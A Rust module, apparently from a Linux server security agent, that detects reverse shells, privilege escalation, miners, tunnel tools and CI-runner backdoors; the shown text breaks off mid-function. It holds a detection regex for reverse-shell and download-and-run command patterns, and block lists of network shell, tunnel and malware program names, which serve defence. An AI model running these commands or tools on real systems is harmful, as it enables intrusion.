//! Detections in the agent (plan stage C, first expansion stage):
//!
//! - **Process starts** via the kernel's proc connector (netlink, requires CAP_NET_ADMIN,
//!   no eBPF): web server/PHP starts a network tool or a typical attack command.
//! - **Reverse shell**: shell/interpreter whose stdin/stdout is an outgoing TCP connection.
//! - **Outgoing connections** (every 20 s): SMTP from a non-mail server (spam), mining ports/programs.
//!
//! - **Deploy activity** (info): deploy/update command started inside a known app root (`deploy`).
//!
//! Read only, block nothing. Every detection carries the process chain and a key for
//! deduplication on the server.

pub mod beacon;
pub mod behavior;
pub mod deploy;
pub mod execns;
pub mod extra;
pub mod filerules;
pub mod guards;
pub mod lateral;
pub mod mailq;
pub mod namespace;
pub mod dns;
pub mod net;
pub mod overlay;
pub mod proc;
pub mod procconn;
pub mod ransom;
pub mod runners;
pub mod scrub;
pub mod system;

use std::collections::{HashMap, HashSet};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::OnceLock;
use std::time::{Duration, Instant};

use regex::Regex;
use tyrosd_proto::Detection;

/// Parent processes that handle web requests
const WEB: &[&str] = &["apache2", "httpd", "nginx", "php-fpm", "php", "php-cgi", "lsphp", "frankenphp", "uwsgi", "gunicorn", "node", "caddy", "lighttpd"];
/// Programs whose start from the web server is almost always an attack
const NET_TOOLS: &[&str] = &["nc", "ncat", "netcat", "nc.traditional", "nc.openbsd", "socat", "telnet", "nmap", "masscan"];
/// Shells and interpreters (reverse shell)
const SHELLS: &[&str] = &["sh", "bash", "dash", "zsh", "ksh", "ash", "busybox", "python", "python2", "python3", "perl", "ruby", "php", "lua", "node", "nc", "ncat", "socat"];
/// Mail servers that are allowed to speak SMTP to the outside
const MTA: &[&str] = &["master", "smtp", "postfix", "exim", "exim4", "sendmail", "opensmtpd", "smtpd", "msmtp", "ssmtp", "nullmailer-send", "dma", "postdrop"];
/// Tunnel and remote-access tools that attackers use for persistent access (GSocket campaign 2026, chisel, frp …)
const TUNNEL: &[&str] = &["gs-netcat", "gsocket", "gs-sftp", "gs-mount", "chisel", "frpc", "frps", "ngrok", "rathole", "cloudflared", "bore", "tor", "devtunnel", "gost", "code"];
/// known miner/malware program names
const MALWARE: &[&str] = &["xmrig", "kinsing", "kdevtmpfsi", "minerd", "cpuminer", "xmr-stak", "t-rex", "nbminer", "lolminer", "sysupdate", "networkservice", "kthreaddi", "dbused"];
/// Package management/installers: checked via the program file (`trust::installer_ancestor`), not via the name
use tyrosd_core::trust;

pub use deploy::set_app_roots;

/// Program file is in a temporary/hidden directory or was deleted after the start.
/// `pid`: process (for the AppImage check: the process's user must match the FUSE mount).
pub fn odd_exe(exe: &str, pid: Option<i32>) -> Option<&'static str> {
    // mounted AppImages (e.g. Collabora in Nextcloud) legitimately run from /tmp/.mount_* – only with a real FUSE mount
    // owned by root or by the process's user
    if trust::appimage_for(exe, pid) {
        return None;
    }
    if exe.starts_with("/memfd:") {
        return Some("Program runs only from memory (memfd) – there is no file on disk");
    }
    if let Some(orig) = exe.strip_suffix(" (deleted)") {
        // replaced by an update (file is back, service just not restarted) → no suspicion.
        // Only in system directories: otherwise an attacker simply puts a file with the same name there after deleting.
        const SYS: &[&str] = &["/usr/", "/bin/", "/sbin/", "/lib/", "/lib64/", "/lib32/", "/libx32/", "/opt/"];
        if SYS.iter().any(|d| orig.starts_with(d)) && !orig.contains("/../") && std::path::Path::new(orig).exists() {
            return None;
        }
        return Some("Program file was deleted after start");
    }
    if ["/tmp/", "/var/tmp/", "/dev/shm/", "/run/user/"].iter().any(|d| exe.starts_with(d)) {
        return Some("Program runs from a temporary folder");
    }
    const DEV: &[&str] = &["/.cache/", "/.local/", "/.nvm/", "/.cargo/", "/.rustup/", "/.vscode-server/", "/.cursor-server/", "/.pyenv/", "/.rbenv/", "/.deno/", "/.bun/",
        "/.sdkman/", "/.gradle/", "/.m2/", "/.npm/", "/.yarn/", "/.dotnet/", "/.config/", "/.volta/", "/.asdf/", "/.composer/", "/.wp-cli/"];
    if exe.contains("/.") && !DEV.iter().any(|d| exe.contains(d)) {
        return Some("Program is located in a hidden folder");
    }
    None
}

/// The program is a mail server (`MTA`) – decided by its program file, which must be a system program (RB-1, 0.9.15):
/// a spam script named `postfix` or copied to `/tmp/exim4` is no mail server
fn mail_server(exe: &str, cmdline: &str, file_ok: &dyn Fn(&str) -> bool) -> bool {
    trust::program_identity(exe, cmdline, file_ok).is_some_and(|f| MTA.contains(&base(&f)))
}

/// 0.9.15: Docker CLI plugin (`/root/.docker/cli-plugins/docker-compose`) – the documented folder for a user's own CLI
/// plugins, the docker CLI starts them as child processes (live 08.12.2026: `docker-compose ← docker ← bash ← sshd` as
/// "program in a hidden folder"). Exempt only if the parent's program is the docker CLI by **path** (`/usr/bin/docker`;
/// a process merely named docker does not count) and the plugin is a `docker-<name>` file directly in the plugin folder
/// of root or of a user under /home (not in a web account's home such as /var/www/.docker).
fn docker_cli_plugin(exe: &str, parent_exe: Option<&str>) -> bool {
    static R: OnceLock<Regex> = OnceLock::new();
    let plugin = R.get_or_init(|| Regex::new(r"^(?:/root|/home/[A-Za-z0-9._-]+)/\.docker/cli-plugins/docker-[a-z0-9][a-z0-9_-]{0,40}$").unwrap());
    matches!(parent_exe, Some("/usr/bin/docker" | "/bin/docker")) && plugin.is_match(exe) && !exe.contains("/../")
}

/// 0.9.22 (F6): `go run` / `go test` start the freshly built program from `/tmp/go-build<digits>/b001/exe/<name>` (or
/// `/tmp/go-build<digits>/b001/<pkg>.test`). Not odd if the **direct parent** is the Go tool: its program is named `go`
/// and is a system program (`trust::system_program_file`, like RB-1) - or, inside a container whose files the host cannot
/// see, lies at a known Go install path. A program of the same name started by anything else (or by a renamed `go`) is still
/// reported. `links` = [process, parent, ...] from `proc::links`.
fn go_build_artifact(exe: &str, links: &[proc::Link], file_ok: &dyn Fn(&str) -> bool) -> bool {
    static R: OnceLock<Regex> = OnceLock::new();
    let r = R.get_or_init(|| Regex::new(r"^/tmp/go-build[0-9]{1,12}/b001/(?:exe/[A-Za-z0-9._-]{1,80}|[A-Za-z0-9._-]{1,80}\.test)$").unwrap());
    if !r.is_match(exe) {
        return false;
    }
    let Some(go) = links.get(1) else { return false };
    if go.comm != "go" || base(&go.exe) != "go" || !trust::program_dir(&go.exe) {
        return false;
    }
    const CONTAINER_GO: &[&str] = &["/usr/local/go/bin/go", "/usr/bin/go", "/usr/lib/go/bin/go", "/usr/local/bin/go"];
    file_ok(&go.exe)
        || (CONTAINER_GO.contains(&go.exe.as_str()) && links.iter().skip(2).any(|l| l.comm.starts_with("containerd-shim") || matches!(l.comm.as_str(), "runc" | "crun" | "conmon")))
}

/// typical mining pool ports
/// (without 5555/6666/7777/9000 – legitimate services such as MinIO, Portainer, php-fpm often run there)
const MINING_PORTS: &[u16] = &[3333, 3334, 3357, 4444, 14433, 14444, 20580, 45560, 45700];

fn suspicious_cmd() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| {
        Regex::new(
            r#"(?i)/dev/(tcp|udp)/|\b(nc|ncat|netcat)\b.*\s-(e|c)\s|\b(bash|sh)\s+-i\b|python[0-9.]*\s+-c\s.*socket|perl\s+-e\s.*socket|socat\s.*exec|base64\s+(-d|--decode)|(curl|wget)\s[^|]*\|\s*(ba)?sh|chmod\s+\+x\s+/(tmp|dev/shm|var/tmp)|(^|[\s;&|('"`])mkfifo\s+\S|^\S*/mkfifo\s+\S|xmrig|stratum\+tcp|/tmp/\.[a-z0-9]"#,
        )
        .unwrap()
    })
}

/// An AppImage unmounting itself on exit (`fusermount -u -q -z -- /tmp/.mount_CollabXXXX`): the mount is often already
/// gone when the agent looks, so the AppImage path is not recognised by its mount (data check 01.12.2026, Collabora
/// Office). Only a plain unmount of exactly one `/tmp/.mount_*` folder, nothing else on the command line.
/// dracut (initramfs build during a kernel update on RHEL-like systems) creates a FIFO in its own temporary folder
/// (`mkfifo /var/tmp/dracut.XXXXXX/systemd-cat`). Its subshell is often gone before the start is evaluated, so the
/// package-manager chain cannot always be verified (quiet test Rocky 9, 2026-12-04). Only the plain command, only in
/// dracut's temporary folder, only with dracut in the chain – a reverse shell built on a FIFO still matches the other
/// patterns (nc -e, sh -i, /dev/tcp …).
fn dracut_fifo(cmd: &str, chain: &[String]) -> bool {
    static R: OnceLock<Regex> = OnceLock::new();
    chain.iter().any(|c| c == "dracut")
        && R.get_or_init(|| Regex::new(r"^(\S*/)?mkfifo(\s+-m\s*[0-7]{3,4})?\s+/(var/)?tmp/dracut\.[A-Za-z0-9]{6,12}/[A-Za-z0-9._-]+$").unwrap()).is_match(cmd.trim())
}

fn appimage_unmount(cmd: &str) -> bool {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| Regex::new(r"^(\S*/)?fusermount3?(\s+-[uqz]+)+(\s+--)?\s+/tmp/\.mount_[A-Za-z0-9]{2,40}/?$").unwrap()).is_match(cmd.trim())
}

/// The official tyrosec installer/update (`curl … https://get.tyrosec.com/install.sh | sh …`) is not a suspicious
/// command – but only if the command line fetches nothing but get.tyrosec.com addresses and nothing else suspicious
/// remains once the installer call is removed (an appended `; curl other | sh` is still reported).
pub fn official_installer(cmdline: &str) -> bool {
    static URL: OnceLock<Regex> = OnceLock::new();
    static PIPE: OnceLock<Regex> = OnceLock::new();
    let c = cmdline.to_lowercase();
    if !c.contains("https://get.tyrosec.com/install.sh") {
        return false;
    }
    let url = URL.get_or_init(|| Regex::new(r#"\b(https?|ftp)://[^\s'"|;&)]+"#).unwrap());
    if url.find_iter(&c).any(|m| !m.as_str().starts_with("https://get.tyrosec.com/") && !m.as_str().starts_with("https://ingest.tyrosec.com")) {
        return false;
    }
    let pipe = PIPE.get_or_init(|| Regex::new(r#"(curl|wget)\s[^|;&]*https://get\.tyrosec\.com/install\.sh[^|;&]*\|\s*(sudo\s+)?(ba)?sh\b"#).unwrap());
    !suspicious_cmd().is_match(&pipe.replace_all(&c, " "))
}

/// `base64 -d` alone is everyday use (apt-key, Google Chrome's cron script, certificate scripts).
/// It is suspicious when the result is executed directly: the calling shell command line pipes
/// it into an interpreter (`… | base64 -d | sh`) or evaluates it (`eval`, `$(… base64 -d …)`, `<(…)`).
/// Calls from the web server are not affected by this (rule 2 above, critical).
fn harmless_base64(hit: &str, pid: i32) -> bool {
    if !hit.to_ascii_lowercase().starts_with("base64") {
        return false;
    }
    // parent from /proc, or from the process memory if base64 (or its shell) has already exited
    let pp = tyrosd_core::procinfo::ppid(pid).or_else(|| tyrosd_core::proctable::get(pid, None).map(|e| e.ppid));
    let parent = pp
        .and_then(|pp| {
            std::fs::read(format!("/proc/{pp}/cmdline"))
                .ok()
                .map(|c| String::from_utf8_lossy(&c).replace('\0', " "))
                .or_else(|| tyrosd_core::proctable::get(pp, None).map(|e| e.cmdline))
        })
        .unwrap_or_default();
    !base64_executed(&parent)
}

/// Process whose ancestry is checked (installer, agent): the process itself while it runs, otherwise its nearest
/// ancestor that is still running (via the process memory) – package helpers like `tzdata.config` exit in
/// milliseconds while dpkg/apt still run.
fn anchor(pid: u32, gone: bool) -> i32 {
    if !gone {
        return pid as i32;
    }
    let mut cur = pid as i32;
    for _ in 0..16 {
        let Some(e) = tyrosd_core::proctable::get(cur, None) else { break };
        if e.ppid <= 1 {
            break;
        }
        cur = e.ppid;
        if std::path::Path::new(&format!("/proc/{cur}")).exists() {
            return cur;
        }
    }
    pid as i32
}

/// Does the command line execute decoded base64?
fn base64_executed(cmdline: &str) -> bool {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| {
        Regex::new(r"(?i)base64\s+(-d|--decode)[^;&]*\|\s*(sudo\s+)?(\S*/)?(ba|da|z|k)?sh\b|base64\s+(-d|--decode)[^;&]*\|\s*(\S*/)?(python[0-9.]*|perl|php|ruby|node)\b|eval\b[^;]*base64\s+(-d|--decode)|(\$\(|`|<\()[^)`]*base64\s+(-d|--decode)")
            .unwrap()
    })
    .is_match(cmdline)
}

fn base(s: &str) -> &str {
    s.rsplit('/').next().unwrap_or(s)
}

fn is_web(name: &str) -> bool {
    WEB.iter().any(|w| name == *w || name.starts_with(&format!("{w}-")) || (name.starts_with("php") && w == &"php"))
}

/// Service accounts of web servers (0.9.11). Per-site users of hosting panels are not in the list – they are also SSH
/// users, and their own commands are everyday work.
const WEB_ACCOUNTS: &[&str] = &["www-data", "apache", "nginx", "wwwrun", "http", "lighttpd", "caddy"];

/// uid → name of the web server accounts on this system (read once from /etc/passwd)
fn web_account_uids() -> &'static Vec<(u32, String)> {
    static U: OnceLock<Vec<(u32, String)>> = OnceLock::new();
    U.get_or_init(|| web_accounts_from(&std::fs::read_to_string("/etc/passwd").unwrap_or_default()))
}

fn web_accounts_from(passwd: &str) -> Vec<(u32, String)> {
    passwd
        .lines()
        .filter_map(|l| {
            let f: Vec<&str> = l.split(':').collect();
            let uid = f.get(2)?.parse::<u32>().ok()?;
            // never root, even if an account of that name was mapped to uid 0
            (uid != 0 && WEB_ACCOUNTS.contains(f.first()?)).then(|| (uid, f[0].to_string()))
        })
        .collect()
}

/// V4-01 (0.9.15): PHP written into an application cache folder (`policy::cache_code`) by a program that is not the
/// application itself, in web context. The application writes its cache through PHP (php-fpm, php-cgi, mod_php inside
/// apache2/httpd, LiteSpeed, FrankenPHP, `php bin/console cache:warmup`); a shell, `cp`, `wget`, `python` … running as
/// the web server account or under the web server is how a web shell plants a backdoor there. Not in web context
/// (root or a deploy user copying a release, an admin via `sudo -u www-data` from SSH) → no report.
/// `exe`: program of the writer, `chain`: names [writer, parent, …], `web_account`: writer runs as a web server account.
/// Returns the severity (critical under the web server, high as web server account).
pub fn foreign_cache_writer(exe: &str, chain: &[String], web_account: bool) -> Option<&'static str> {
    let exe = exe.strip_suffix(" (deleted)").unwrap_or(exe);
    if exe.is_empty() {
        return None; // writer unknown: no claim either way
    }
    let web_chain = chain.iter().skip(1).any(|c| is_web(c));
    let login = chain.iter().any(|c| matches!(c.as_str(), "sshd" | "sshd-session" | "login" | "sudo" | "su"));
    if !web_chain && (!web_account || login) {
        return None;
    }
    let b = base(exe);
    let sys = ["/usr/", "/opt/", "/bin/", "/sbin/"].iter().any(|d| exe.starts_with(d)) && !exe.contains("/../");
    let app = is_web(b) || b.starts_with("php") || b.starts_with("lsphp") || b.starts_with("litespeed") || b.starts_with("lshttpd") || b == "unitd";
    if sys && app {
        return None;
    }
    Some(if web_chain { "critical" } else { "high" })
}

/// The process runs (real user) as a web server account → its name (public for the cache-folder check in the agent)
pub fn web_account_of(pid: i32) -> Option<String> {
    web_account(pid)
}

/// The process runs (real user) as a web server account → its name
fn web_account(pid: i32) -> Option<String> {
    let uid = ids(pid).0?;
    web_account_uids().iter().find(|(u, _)| *u == uid).map(|(_, n)| n.clone())
}

/// Root-owned SUID program (sudo, su, passwd, mount, pkexec, chrome-sandbox …): the regular way to become root.
/// Creating one needs root already (reported as new_suid), so its use is no escalation by itself.
fn suid_root(exe: &str) -> bool {
    use std::os::unix::fs::MetadataExt;
    !exe.ends_with(" (deleted)") && !exe.starts_with("/memfd:") && std::fs::metadata(exe).is_ok_and(|m| m.uid() == 0 && m.mode() & 0o4000 != 0)
}

/// Real and effective user of a process: process memory first (also for exited processes), else /proc
fn ids(pid: i32) -> (Option<u32>, Option<u32>) {
    match tyrosd_core::proctable::get(pid, None) {
        Some(e) if e.euid.is_some() => (e.uid, e.euid),
        _ => {
            let e = tyrosd_core::proctable::read(pid);
            (e.as_ref().and_then(|e| e.uid), e.and_then(|e| e.euid))
        }
    }
}

/// was a normal user (real and effective) and is root (effective) now – a root daemon that only lent its effective
/// user (seteuid) and takes root back keeps its real uid 0 and does not count
fn gained_root(prev: (Option<u32>, Option<u32>), euid: u32) -> bool {
    euid == 0 && matches!(prev.0, Some(r) if r != 0) && matches!(prev.1, Some(e) if e != 0)
}

/// D-Bus system service activation: dbus-daemon (user messagebus) starts a service through its SUID helper
/// (dbus-daemon-launch-helper), which replaces itself with the service running as root – the parent then is
/// dbus-daemon and the helper image is gone (data check 30.11.2026: snapperd on openSUSE every night). Only for a
/// root-owned system program that nobody else can write to.
fn dbus_activation(chain: &[String], exe: &str) -> bool {
    use std::os::unix::fs::MetadataExt;
    let from_dbus = chain.get(1).is_some_and(|c| c == "dbus-daemon" || c == "dbus-broker-lau" || c == "dbus-broker");
    let system = ["/usr/sbin/", "/usr/bin/", "/usr/lib/", "/usr/lib64/", "/usr/libexec/", "/sbin/", "/bin/", "/lib/"].iter().any(|d| exe.starts_with(d));
    from_dbus && system && std::fs::metadata(exe).is_ok_and(|m| m.uid() == 0 && m.mode() & 0o022 == 0)
}

/// Desktop file portal (data check 30.11.2026, 2× a day on a desktop): xdg-document-portal forks and runs the SUID helper
/// fusermount3 to mount its FUSE file system. The agent only sees the short-lived child after it ended – with the
/// portal's own name and image (fork before exec). Exempt only for that: same name for child and parent, root-owned
/// portal program in a system folder, process already gone.
fn fuse_portal(chain: &[String], exe: &str, gone: bool) -> bool {
    use std::os::unix::fs::MetadataExt;
    let portal = |c: &String| c == "xdg-document-po" || c == "fusermount3" || c == "fusermount";
    gone && chain.first().is_some_and(portal)
        && chain.get(1).is_some_and(|c| c == "xdg-document-po")
        && (exe.ends_with("/xdg-document-portal") || exe.ends_with("/fusermount3") || exe.ends_with("/fusermount"))
        && ["/usr/libexec/", "/usr/lib/", "/usr/lib64/", "/usr/bin/", "/bin/"].iter().any(|d| exe.starts_with(d))
        && std::fs::metadata(exe).is_ok_and(|m| m.uid() == 0 && m.mode() & 0o022 == 0)
}

/// 0.9.13: fusermount/fusermount3 – the FUSE mount helper is a regular SUID program (desktop portals, AppImages,
/// sshfs/rclone mounts of a user run it). Live: 113 hits `fusermount3 ← xdg-document-po ← systemd`, uid 1000 → root, where
/// the program path did not prove the SUID helper (process gone without a recorded path, the portal's image recorded
/// before the exec, or the helper replaced by an update). Counts like `suid_root` when the process is named like the
/// helper, its recorded program (if any) is the helper or the portal in a system folder, and a root-owned SUID helper
/// is installed in a system folder (`installed` = `suid_root`). A program of that name elsewhere (/tmp …) still counts.
fn fuse_helper(comm: &str, exe: &str, installed: impl Fn(&str) -> bool) -> bool {
    let helper = |n: &str| n == "fusermount" || n == "fusermount3";
    let e = exe.strip_suffix(" (deleted)").unwrap_or(exe);
    if !helper(comm) {
        return false;
    }
    const SYS: &[&str] = &["/usr/bin/", "/bin/", "/usr/sbin/", "/sbin/", "/usr/libexec/", "/usr/lib/", "/usr/lib64/"];
    let known = e.is_empty() || (SYS.iter().any(|d| e.starts_with(d)) && !e.contains("/../") && (helper(base(e)) || base(e) == "xdg-document-portal"));
    known && ["/usr/bin/fusermount3", "/bin/fusermount3", "/usr/bin/fusermount", "/bin/fusermount"].iter().any(|h| installed(h))
}

/// Root-owned program that nobody else can write to
fn system_program(exe: &str) -> bool {
    use std::os::unix::fs::MetadataExt;
    std::fs::metadata(exe).is_ok_and(|m| m.uid() == 0 && m.mode() & 0o022 == 0)
}

/// 0.9.14: the desktop file portal's FUSE helper seen even later than in `fuse_portal`/`fuse_helper` – the short-lived
/// child had already ended and the process memory holds neither its name nor its program (fork seen, exec not).
/// Exempt only when its direct parent is xdg-document-portal as a root-owned program in a system folder (`sys_prog`),
/// started by the user's systemd or D-Bus (`grand`) without a preloaded library (`parent_env`: the parent's
/// /proc/<pid>/environ, None = unreadable → no exception), and a root-owned SUID FUSE helper is installed
/// (`installed`). Review 0.9.14: a user could run the real portal program with LD_PRELOAD and fork a child that drops
/// its name (prctl) before a kernel exploit – such a parent, a name of digits or any other parent keep the normal check.
fn unnamed_portal_child(
    p: &proc::Info,
    parent: Option<&proc::Info>,
    grand: Option<&proc::Info>,
    parent_env: Option<&[u8]>,
    installed: impl Fn(&str) -> bool,
    sys_prog: impl Fn(&str) -> bool,
) -> bool {
    let (Some(pp), Some(gp), Some(env)) = (parent, grand, parent_env) else { return false };
    let preload = env.split(|b| *b == 0).any(|v| v.starts_with(b"LD_PRELOAD=") || v.starts_with(b"LD_LIBRARY_PATH=") || v.starts_with(b"LD_AUDIT="));
    let launcher = gp.comm == "systemd" || gp.comm.starts_with("dbus-");
    let nameless = p.comm.trim().is_empty();
    let pexe = pp.exe.as_str();
    !preload
        && launcher
        && p.gone
        && nameless
        && p.exe.trim().is_empty()
        && pp.comm == "xdg-document-po"
        && base(pexe) == "xdg-document-portal"
        && !pexe.contains("/../")
        && ["/usr/libexec/", "/usr/lib/", "/usr/lib64/", "/usr/bin/", "/bin/"].iter().any(|d| pexe.starts_with(d))
        && sys_prog(pexe)
        && ["/usr/bin/fusermount3", "/bin/fusermount3", "/usr/bin/fusermount", "/bin/fusermount"].iter().any(|h| installed(h))
}

/// D-Bus service activation seen without its parent (data check 01.12.2026: snapperd on openSUSE, parent dbus-daemon
/// already gone → `dbus_activation` did not match): the launch helper runs as the D-Bus user and execs the service as
/// root. Exempt if the previous user is the D-Bus system user and the program is a root-owned system program.
fn from_messagebus(prev_uid: u32, exe: &str) -> bool {
    use std::os::unix::fs::MetadataExt;
    let name = std::fs::read_to_string("/etc/passwd").ok().and_then(|t| {
        t.lines().find_map(|l| {
            let f: Vec<&str> = l.split(':').collect();
            (f.len() > 2 && f[2] == prev_uid.to_string()).then(|| f[0].to_string())
        })
    });
    let system = ["/usr/sbin/", "/usr/bin/", "/usr/lib/", "/usr/lib64/", "/usr/libexec/", "/sbin/", "/bin/", "/lib/"].iter().any(|d| exe.starts_with(d));
    matches!(name.as_deref(), Some("messagebus" | "dbus")) && prev_uid < 1000 && system
        && std::fs::metadata(exe).is_ok_and(|m| m.uid() == 0 && m.mode() & 0o022 == 0)
}

/// `bash -c 'echo … | sudo -S …'` (data check 01.12.2026): the shell forks for the `sudo` part of the pipeline, sudo
/// (SUID) becomes root and exits at once. The agent only knows the forked shell's image from before the exec, so the
/// short-lived child looks like "bash became root". Exempt only for an already ended process whose recorded image is a
/// shell and whose command line runs sudo as a pipeline element – sudo itself asks for the password.
fn sudo_pipeline(p: &proc::Info) -> bool {
    static R: OnceLock<Regex> = OnceLock::new();
    let shell = ["bash", "sh", "dash", "zsh"].contains(&base(&p.exe));
    p.gone && shell && R.get_or_init(|| Regex::new(r"\|\s*sudo\s").unwrap()).is_match(&p.cmdline)
}

/// E1 – privilege escalation: a process that ran as a normal user becomes root (effective) without a regular SUID
/// program. Covers both the kernel's UID change report (setuid & co. after an exploit) and the start of a root
/// program by a non-root parent (exploit → root shell). Package management and the agent itself are exempt.
pub fn escalation(pid: u32, prev: (Option<u32>, Option<u32>), euid: u32) -> Option<Detection> {
    if !gained_root(prev, euid) {
        return None;
    }
    let prev_euid = prev.1;
    let p = proc::info(pid)?;
    if suid_root(&p.exe) || fuse_helper(&p.comm, &p.exe, suid_root) {
        return None;
    }
    let anc = anchor(pid, p.gone);
    if trust::installer_ancestor(anc, 16) || trust::own_descendant(anc, 16) {
        return None;
    }
    let chain = proc::chain(pid, 8);
    let was = prev_euid.unwrap_or_default();
    if dbus_activation(&chain, &p.exe) || fuse_portal(&chain, &p.exe, p.gone) || from_messagebus(was, &p.exe) || sudo_pipeline(&p) {
        return None;
    }
    if p.gone && p.exe.is_empty() && p.ppid > 1 {
        let parent = proc::info(p.ppid);
        let grand = parent.as_ref().filter(|pp| pp.ppid > 0).and_then(|pp| proc::info(pp.ppid));
        // environ only of the live parent (an ended parent gives no environment → no exception)
        let env = parent.as_ref().filter(|pp| !pp.gone).and_then(|_| std::fs::read(format!("/proc/{}/environ", p.ppid)).ok());
        if unnamed_portal_child(&p, parent.as_ref(), grand.as_ref(), env.as_deref(), suid_root, system_program) {
            return None;
        }
    }
    let web = chain.iter().skip(1).any(|c| is_web(c));
    let odd = odd_exe(&p.exe, (!p.gone).then_some(pid as i32));
    Some(det(
        "privilege_escalation",
        if web || odd.is_some() { "critical" } else { "high" },
        format!("Process became root without sudo/su: {}", p.comm),
        format!(
            "{}\nProgram: {}\nUser changed from uid {was} to root without a regular SUID program (sudo, su …) – typical of a successful privilege escalation exploit{}",
            p.cmdline,
            p.exe,
            odd.map(|w| format!("\n{w}")).unwrap_or_default()
        ),
        &p,
        chain,
        format!("{}|{was}", p.exe),
    ))
}

/// E2 – tunnel/remote-access tool (name, typical command line or GSocket environment)
fn tunnel_tool(p: &proc::Info) -> Option<String> {
    let exe = base(&p.exe);
    let c = p.cmdline.to_ascii_lowercase();
    for t in TUNNEL {
        if exe == *t || p.comm == *t {
            // cloudflared/bore also exist for other purposes – only their tunnel mode counts
            // `code` (VS Code CLI) only in tunnel mode
            if (*t == "cloudflared" && !c.contains("tunnel")) || (*t == "bore" && !c.contains(" local")) || (*t == "code" && !c.contains(" tunnel")) {
                continue;
            }
            return Some((*t).to_string());
        }
    }
    if (exe == "socat" || p.comm == "socat") && c.contains("tcp-listen") && (c.contains("exec:") || c.contains("system:")) {
        return Some("socat listener with program".into());
    }
    if !p.gone {
        if let Ok(env) = std::fs::read(format!("/proc/{}/environ", p.pid)) {
            if env.split(|b| *b == 0).any(|v| v.starts_with(b"GSOCKET_ARGS=") || v.starts_with(b"GS_ARGS=")) {
                return Some("GSocket (environment)".into());
            }
        }
    }
    None
}

/// E2 – a normal program that names itself like a kernel thread („[kworker/0:1]“); real kernel threads have no program file
fn disguised_kthread(p: &proc::Info) -> bool {
    // the program name (argv[0]) counts, not the whole command line – malware keeps its arguments behind the fake name
    // (test 28.11.2026: `exec -a "[kworker/0:3-events]" prog 30` was missed)
    let c = p.cmdline.trim();
    let first = c.split(' ').next().unwrap_or("");
    let looks = first.len() > 2 && first.starts_with('[') && first.ends_with(']');
    looks && !p.exe.is_empty()
}

/// N5 (plan 2026-11-30): self-hosted CI runner (GitHub Actions). npm worms (Shai-Hulud, Nov 2025) register one named
/// “SHA1HULUD” as a backdoor: whoever controls the repository can then run commands on the server. A runner the team set
/// up on purpose is marked as known once in the central server.
pub fn build_runner(p: &proc::Info, chain: &[String]) -> Option<Detection> {
    let exe = base(&p.exe);
    let c = p.cmdline.to_ascii_lowercase();
    let runner = ["Runner.Listener", "Runner.Worker"].iter().any(|n| exe == *n || p.comm == *n)
        || p.exe.contains("/actions-runner/")
        || (c.contains("actions-runner") && (c.contains("run.sh") || c.contains("runsvc.sh")));
    if !runner {
        // plan B6/T2-A: other CI agents (GitLab, Drone, Jenkins, TeamCity, Buildkite …) – the GitHub branch below stays as it was
        return other_runner(p, chain);
    }
    let worm = c.contains("sha1hulud") || p.exe.to_ascii_lowercase().contains("sha1hulud");
    Some(det(
        "build_runner",
        if worm { "critical" } else { "high" },
        format!("Self-hosted build runner running: {}", if worm { "SHA1HULUD (npm worm)" } else { exe }),
        format!("{}
Program: {}
A self-hosted CI runner executes commands from a code repository on this server. npm worms (Shai-Hulud) install one as a backdoor. If your team runs it on purpose, mark it as known.", p.cmdline, p.exe),
        p,
        chain.to_vec(),
        format!("runner|{}", p.exe),
    ))
}

/// Plan B6/T2-A: a CI agent other than the GitHub runner (`runners::kind`). Severity of the kind (medium; Azure high), raised to
/// critical for a program in a temporary/hidden folder or with a web server in the chain, and for the worm name.
/// "Known" key per kind: `runner|<id>|<program>` (the GitHub key `runner|<program>` is untouched).
fn other_runner(p: &proc::Info, chain: &[String]) -> Option<Detection> {
    let kind = runners::kind_of(&p.comm, &p.exe, &p.cmdline)?;
    let c = p.cmdline.to_ascii_lowercase();
    let worm = c.contains("sha1hulud") || p.exe.to_ascii_lowercase().contains("sha1hulud");
    let web = chain.iter().skip(1).any(|x| is_web(x));
    let odd = odd_exe(&p.exe, (!p.gone).then_some(p.pid as i32));
    let sev = if worm || web || odd.is_some() { "critical" } else { kind.sev };
    Some(det(
        "build_runner",
        sev,
        format!("Self-hosted build runner running: {}{}", kind.name, if worm { " (SHA1HULUD – npm worm name)" } else { "" }),
        format!(
            "{}\nProgram: {}\nA self-hosted CI agent ({}) executes commands from a code repository or CI server on this host – everyone who can push code to a connected project can run commands as the agent's account. If your team runs it on purpose, mark it as known.{}",
            p.cmdline,
            p.exe,
            kind.name,
            odd.map(|w| format!("\n{w}")).unwrap_or_default()
        ),
        p,
        chain.to_vec(),
        format!("runner|{}|{}", kind.id, p.exe),
    ))
}

/// Plan B6/T3 (rule `overlay_agent`): a Tailscale/ZeroTier/NetBird/Nebula/Headscale daemon started. Information by default
/// (customers use them legitimately), low when the program lies outside the package folders, high for a temporary/hidden
/// folder, critical with a web server in the chain. A start by the package manager is only noted. The central server shows
/// the first start per host once and raises it together with earlier attack alerts. Reports only – nothing is stopped.
fn overlay_agent(pid: u32, p: &proc::Info, chain: &[String]) -> Option<Detection> {
    let o = overlay::kind_of(&p.comm, &p.exe, &p.cmdline)?;
    let web = chain.iter().skip(1).any(|c| is_web(c));
    let odd = odd_exe(&p.exe, (!p.gone).then_some(pid as i32));
    let installer = chain.iter().skip(1).any(|c| matches!(c.as_str(), "dpkg" | "apt" | "apt-get" | "rpm" | "dnf" | "yum" | "zypper" | "apk" | "pacman" | "postinst" | "needrestart"));
    let sev = if web {
        "critical"
    } else if odd.is_some() {
        "high"
    } else if overlay::outside_packages(&p.exe) {
        "low"
    } else {
        "info"
    };
    Some(det(
        "overlay_agent",
        sev,
        format!("Overlay VPN agent started: {}", o.name),
        format!(
            "{}\nProgram: {}\nOverlay VPN agents ({}) connect this server to a private network that runs past your firewall – normal if you set it up, a back door if not. If you use it on purpose, mark it as known.{}{}",
            p.cmdline,
            p.exe,
            o.name,
            if installer { "\nStarted by the package manager (installation or update)." } else { "" },
            odd.map(|w| format!("\n{w}")).unwrap_or_default()
        ),
        p,
        chain.to_vec(),
        format!("overlay|{}|{}", o.id, p.exe),
    ))
}

fn tunnel_or_disguise(pid: u32, p: &proc::Info, chain: &[String]) -> Option<Detection> {
